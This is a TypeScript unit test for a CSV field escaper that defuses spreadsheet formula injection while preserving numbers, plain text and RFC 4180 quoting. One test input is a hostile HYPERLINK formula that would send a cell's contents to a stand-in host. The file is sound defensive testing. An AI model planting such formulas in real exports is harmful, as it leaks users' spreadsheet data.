import assert from 'node:assert/strict'
import { test } from 'node:test'

import { csvField } from '../../src/services/csv.ts'

test('a field that would run as a formula is neutralised', () => {
  assert.equal(csvField('=HYPERLINK("http://x/"&A1)'), `"'=HYPERLINK(""http://x/""&A1)"`)
  assert.equal(csvField('@SUM(A1)'), "'@SUM(A1)")
  assert.equal(csvField('-cmd'), "'-cmd")
  assert.equal(csvField('+1+1'), "'+1+1")
  assert.equal(csvField('\t=1'), "'\t=1")
})

test('numbers and ordinary text are left alone', () => {
  for (const plain of ['-3', '+4.5', '42', 'fix the = sign', 'a - b', '']) {
    assert.equal(csvField(plain), plain)
  }
})

test('quoting still follows RFC 4180', () => {
  assert.equal(csvField('a,b'), '"a,b"')
  assert.equal(csvField('say "hi"'), '"say ""hi"""')
  assert.equal(csvField('two\nlines'), '"two\nlines"')
})
